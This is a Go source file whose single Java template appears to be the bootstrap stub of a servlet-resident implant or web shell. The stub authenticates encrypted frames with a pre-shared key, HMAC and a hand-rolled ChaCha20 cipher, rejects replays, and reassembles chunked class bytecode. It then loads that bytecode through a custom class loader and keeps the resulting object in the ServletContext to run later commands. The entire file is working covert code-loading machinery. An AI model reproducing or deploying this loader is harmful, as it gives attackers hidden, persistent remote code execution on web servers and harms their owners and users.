package hooks

const javaBootstrapTemplate = `
private static volatile byte[] nnPRK;
private static volatile byte[][] nnKeys = new byte[5][];
private static volatile byte[] nnBootID;
private static final String[] nnReplay = new String[256];
private static int nnReplayPos;
private static final NNStage[] nnTransfers = new NNStage[4];
private static final java.security.SecureRandom nnRandom = new java.security.SecureRandom();

private static final class NNStage {
String transferID, className, digest;
ByteArrayOutputStream payload;
int next, length;
boolean compressed;
long touched;
}

private static byte[] nnHmac(byte[] key, byte[] value) throws Exception {
javax.crypto.Mac mac = javax.crypto.Mac.getInstance("HmacSHA256");
mac.init(new javax.crypto.spec.SecretKeySpec(key, "HmacSHA256"));
return mac.doFinal(value);
}

private static void nnInitStub() throws Exception {
if (nnPRK != null) return;
synchronized (NN_LOCK) {
if (nnPRK != null) return;
nnPRK = nnHmac(nnHexToBytes(NN_SITE_BASE_ID_HEX), nnHexToBytes(NN_PSK_HEX));
String[] labels = new String[]{"magic", "c2e/enc", "c2e/mac", "e2c/enc", "e2c/mac"};
for (int index = 0; index < labels.length; index++) nnKeys[index] = nnHmac(nnPRK, nnUTF8Bytes("nnep2/" + labels[index] + "\u0001"));
nnKeys[0] = nnSlice(nnKeys[0], 0, 2);
nnBootID = new byte[8];
nnRandom.nextBytes(nnBootID);
}
}

private static int nnReadInt(byte[] value, int offset) {
return ((value[offset] & 255) << 24) | ((value[offset + 1] & 255) << 16) | ((value[offset + 2] & 255) << 8) | (value[offset + 3] & 255);
}

private static int nnReadShort(byte[] value, int offset) {
return ((value[offset] & 255) << 8) | (value[offset + 1] & 255);
}

private static void nnWriteInt(byte[] value, int offset, int number) {
value[offset] = (byte) (number >>> 24);
value[offset + 1] = (byte) (number >>> 16);
value[offset + 2] = (byte) (number >>> 8);
value[offset + 3] = (byte) number;
}

private static int nnReadLE(byte[] value, int offset) {
return (value[offset] & 255) | ((value[offset + 1] & 255) << 8) | ((value[offset + 2] & 255) << 16) | ((value[offset + 3] & 255) << 24);
}

private static void nnWriteLE(byte[] value, int offset, int number) {
value[offset] = (byte) number;
value[offset + 1] = (byte) (number >>> 8);
value[offset + 2] = (byte) (number >>> 16);
value[offset + 3] = (byte) (number >>> 24);
}

private static void nnRound(int[] work, int first, int second, int third, int fourth) {
work[first] += work[second]; work[fourth] = Integer.rotateLeft(work[fourth] ^ work[first], 16);
work[third] += work[fourth]; work[second] = Integer.rotateLeft(work[second] ^ work[third], 12);
work[first] += work[second]; work[fourth] = Integer.rotateLeft(work[fourth] ^ work[first], 8);
work[third] += work[fourth]; work[second] = Integer.rotateLeft(work[second] ^ work[third], 7);
}

private static byte[] nnChaCha20(byte[] key, byte[] nonce, byte[] source, int offset, int length) {
int[] state = new int[]{0x61707865, 0x3320646e, 0x79622d32, 0x6b206574, 0, 0, 0, 0, 0, 0, 0, 0, 1,
nnReadLE(nonce, 0), nnReadLE(nonce, 4), nnReadLE(nonce, 8)};
for (int index = 0; index < 8; index++) state[4 + index] = nnReadLE(key, index * 4);
int[] work = new int[16];
byte[] block = new byte[64], output = new byte[length];
for (int position = 0; position < length; position += 64) {
System.arraycopy(state, 0, work, 0, 16);
for (int round = 0; round < 10; round++) {
nnRound(work, 0, 4, 8, 12); nnRound(work, 1, 5, 9, 13);
nnRound(work, 2, 6, 10, 14); nnRound(work, 3, 7, 11, 15);
nnRound(work, 0, 5, 10, 15); nnRound(work, 1, 6, 11, 12);
nnRound(work, 2, 7, 8, 13); nnRound(work, 3, 4, 9, 14);
}
for (int word = 0; word < 16; word++) nnWriteLE(block, word * 4, work[word] + state[word]);
int count = Math.min(64, length - position);
for (int index = 0; index < count; index++) output[position + index] = (byte) (source[offset + position + index] ^ block[index]);
state[12]++;
}
return output;
}

private static boolean nnEqual(byte[] left, byte[] right) {
if (left == null || right == null || left.length != right.length) return false;
int difference = 0;
for (int index = 0; index < left.length; index++) difference |= left[index] ^ right[index];
return difference == 0;
}

private static String nnKeyText(byte[] value) throws Exception { return new String(value, "ISO-8859-1"); }

private static boolean nnAccept(byte[] nonce) throws Exception {
String key = nnKeyText(nonce);
synchronized (NN_LOCK) {
for (int index = 0; index < nnReplay.length; index++) if (key.equals(nnReplay[index])) return false;
nnReplay[nnReplayPos] = key;
nnReplayPos = (nnReplayPos + 1) % 256;
return true;
}
}

private static Object[] nnUnpackStub(byte[] wire) throws Exception {
nnInitStub();
if (wire.length < 72 || wire.length > NN_MAX_WIRE_FRAME || !nnEqual(nnSlice(wire, 0, 2), nnKeys[0])) return null;
if (((wire[2] & 255) >>> 4) != 2 || (wire[2] & 15) > 7 || (wire[3] & 1) != 0 || !nnEqual(nnSlice(wire, 4, 16), nnHexToBytes(NN_SITE_BASE_ID_HEX))) return null;
int length = nnReadInt(wire, 52);
if (length < 0 || length != wire.length - 72 || nnReadInt(wire, 48) != 0) return null;
long skew = System.currentTimeMillis() / 1000L - (nnReadInt(wire, 20) & 0xffffffffL);
if (skew < -120L || skew > 120L) return null;
byte[] body = nnSlice(wire, 0, wire.length - 16), tag = nnSlice(nnHmac(nnKeys[2], body), 0, 16);
if (!nnEqual(tag, nnSlice(wire, wire.length - 16, wire.length))) return null;
byte[] nonce = nnSlice(wire, 20, 32);
if (!nnAccept(nonce)) return null;
return new Object[]{Integer.valueOf(wire[2] & 15), Integer.valueOf(wire[3] & 255), nnSlice(wire, 32, 48), nonce,
nnChaCha20(nnKeys[1], nonce, wire, 56, length), nnSlice(wire, 16, 20)};
}

private static byte[] nnPackStub(int mode, int flags, Object[] request, byte[] plain) throws Exception {
byte[] nonce = new byte[12], header = new byte[56];
nnRandom.nextBytes(nonce);
nnWriteInt(nonce, 0, (int) (System.currentTimeMillis() / 1000L));
header[2] = (byte) (32 | mode);
header[3] = (byte) flags;
System.arraycopy(nnKeys[0], 0, header, 0, 2);
System.arraycopy(nnHexToBytes(NN_SITE_BASE_ID_HEX), 0, header, 4, 12);
System.arraycopy((byte[]) request[5], 0, header, 16, 4);
System.arraycopy(nonce, 0, header, 20, 12);
System.arraycopy((byte[]) request[2], 0, header, 32, 16);
nnWriteInt(header, 52, plain.length);
byte[] encrypted = nnChaCha20(nnKeys[3], nonce, plain, 0, plain.length);
byte[] body = nnConcat(header, encrypted);
return nnConcat(body, nnSlice(nnHmac(nnKeys[4], body), 0, 16));
}

private static byte[] nnConcat(byte[] left, byte[] right) {
return nnConcat(left, right, new byte[0]);
}

private static byte[] nnConcat(byte[] left, byte[] right, byte[] last) {
byte[] result = new byte[left.length + right.length + last.length];
System.arraycopy(left, 0, result, 0, left.length);
System.arraycopy(right, 0, result, left.length, right.length);
System.arraycopy(last, 0, result, left.length + right.length, last.length);
return result;
}

private static byte[] nnError(Object[] request, String code) throws Exception {
byte[] head = new byte[]{'N', 'N', 'B', 'S', 1, (byte) 0xff};
return nnPackStub(0, 0x31, request, nnConcat(head, nnUTF8Bytes(code)));
}

private static byte[] nnAck(Object[] request, int status, int next) throws Exception {
byte[] plain = new byte[]{'N', 'N', 'B', 'S', 1, (byte) status, (byte) (next >>> 8), (byte) next};
return nnPackStub(0, 0x21, request, plain);
}

private static byte[] nnExpand(byte[] payload, boolean compressed, byte[] digest) throws Exception {
byte[] raw = payload;
if (compressed) {
java.util.zip.GZIPInputStream input = new java.util.zip.GZIPInputStream(new ByteArrayInputStream(payload));
ByteArrayOutputStream output = new ByteArrayOutputStream();
byte[] buffer = new byte[4096];
int count;
while ((count = input.read(buffer)) >= 0) {
output.write(buffer, 0, count);
if (output.size() > 262144) { input.close(); return null; }
}
input.close();
raw = output.toByteArray();
}
return raw.length <= 262144 && nnEqual(java.security.MessageDigest.getInstance("SHA-256").digest(raw), digest) ? raw : null;
}

private static Object nnCreate(byte[] raw, String className, Object request, ServletContext application) throws Exception {
if (!className.matches("[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*")) throw new IllegalArgumentException("invalid connector class name");
NNBridgeLoader loader = new NNBridgeLoader(Thread.currentThread().getContextClassLoader());
Class<?> connectorType = loader.define(className, raw);
int flags = nnJakartaRequest(request.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP;
return connectorType.getConstructor(byte[].class, byte[].class, Integer.TYPE, Object.class).newInstance(
nnHexToBytes(NN_PSK_HEX), nnHexToBytes(NN_SITE_BASE_ID_HEX), Integer.valueOf(flags), nnHostHook(application));
}

private static byte[] nnStage(Object[] request, byte[] plain, Object servletRequest, ServletContext application) throws Exception {
if (plain.length < 56 || !"NNBS\u0001".equals(nnUTF8String(plain, 0, 5))) return nnError(request, "chunk_invalid");
int operation = plain[5] & 255, compression = plain[6] & 255, metadataLength = plain[7] & 255;
int index = nnReadShort(plain, 16), total = nnReadShort(plain, 18), length = nnReadInt(plain, 20);
if (total < 1 || total > 64 || index >= total || length < 1 || length > 262144 || metadataLength < 1 || metadataLength > 128
|| compression > 1 || plain.length < 56 + metadataLength) return nnError(request, "chunk_invalid");
String transferID = nnKeyText(nnSlice(plain, 8, 16)), digest = nnKeyText(nnSlice(plain, 24, 56));
String className = nnUTF8String(plain, 56, metadataLength);
byte[] payload = nnSlice(plain, 56 + metadataLength, plain.length);
if (operation == 2) {
if (index != 0 || total != 1 || payload.length < 4 + length + 72 || nnReadInt(payload, 0) != length) return nnError(request, "chunk_invalid");
try {
byte[] raw = nnExpand(nnSlice(payload, 4, 4 + length), compression == 1, nnSlice(plain, 24, 56));
if (raw == null) return nnError(request, "digest_mismatch");
byte[] outWire = nnInvoke(nnCreate(raw, className, servletRequest, application), nnSlice(payload, 4 + length, payload.length), (int) (System.currentTimeMillis() / 1000L));
return outWire != null ? outWire : nnError(request, "load_failed");
} catch (Throwable failure) { return nnError(request, "load_failed"); }
}
if (operation != 1) return nnError(request, "chunk_invalid");
synchronized (NN_LOCK) {
if (application.getAttribute(NN_ATTR_KEY) != null) return nnAck(request, 1, 0);
long now = System.currentTimeMillis();
NNStage transfer = null;
int free = -1, transferSlot = -1;
for (int slot = 0; slot < nnTransfers.length; slot++) {
NNStage candidate = nnTransfers[slot];
if (candidate != null && now - candidate.touched > 60000L) { nnTransfers[slot] = null; candidate = null; }
if (candidate == null) free = slot;
else if (candidate.transferID.equals(transferID)) { transfer = candidate; transferSlot = slot; }
}
if (transfer == null) {
if (index != 0 || free < 0) return nnError(request, "chunk_invalid");
transferSlot = free;
transfer = new NNStage();
transfer.transferID = transferID;
transfer.className = className;
transfer.digest = digest;
transfer.payload = new ByteArrayOutputStream(length);
transfer.length = length;
transfer.compressed = compression == 1;
nnTransfers[free] = transfer;
}
if (transfer.next != index || transfer.length != length || transfer.compressed != (compression == 1)
|| !transfer.digest.equals(digest) || !transfer.className.equals(className) || transfer.payload.size() + payload.length > length) {
nnTransfers[transferSlot] = null;
return nnError(request, "chunk_invalid");
}
transfer.payload.write(payload, 0, payload.length);
transfer.next++;
transfer.touched = now;
if (index + 1 < total) return nnAck(request, 0, index + 1);
nnTransfers[transferSlot] = null;
if (transfer.payload.size() != length) return nnError(request, "chunk_invalid");
try {
byte[] raw = nnExpand(transfer.payload.toByteArray(), transfer.compressed, nnSlice(plain, 24, 56));
if (raw == null) return nnError(request, "digest_mismatch");
Object created = nnCreate(raw, transfer.className, servletRequest, application);
if (application.getAttribute(NN_ATTR_KEY) == null) application.setAttribute(NN_ATTR_KEY, created);
return nnAck(request, 1, 0);
} catch (Throwable failure) { return nnError(request, "load_failed"); }
}
}

private static byte[] nnBootstrapProcess(byte[] wire, Object servletRequest, ServletContext application) throws Exception {
Object active = application.getAttribute(NN_ATTR_KEY);
if (active != null && (wire[3] & 0x20) == 0) return nnInvoke(active, wire, (int) (System.currentTimeMillis() / 1000L));
Object[] request = nnUnpackStub(wire);
if (request == null) return null;
if ((((Integer) request[1]).intValue() & 0x20) != 0) return nnStage(request, (byte[]) request[4], servletRequest, application);
byte[] challenge = new byte[24];
System.arraycopy(nnUTF8Bytes("NNBS\u0001"), 0, challenge, 0, 5);
challenge[5] = 1;
challenge[6] = 5;
nnWriteInt(challenge, 8, nnJakartaRequest(servletRequest.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP);
nnWriteInt(challenge, 12, 262144);
System.arraycopy(nnBootID, 0, challenge, 16, 8);
return nnPackStub(((Integer) request[0]).intValue(), 0x31, request, challenge);
}
`
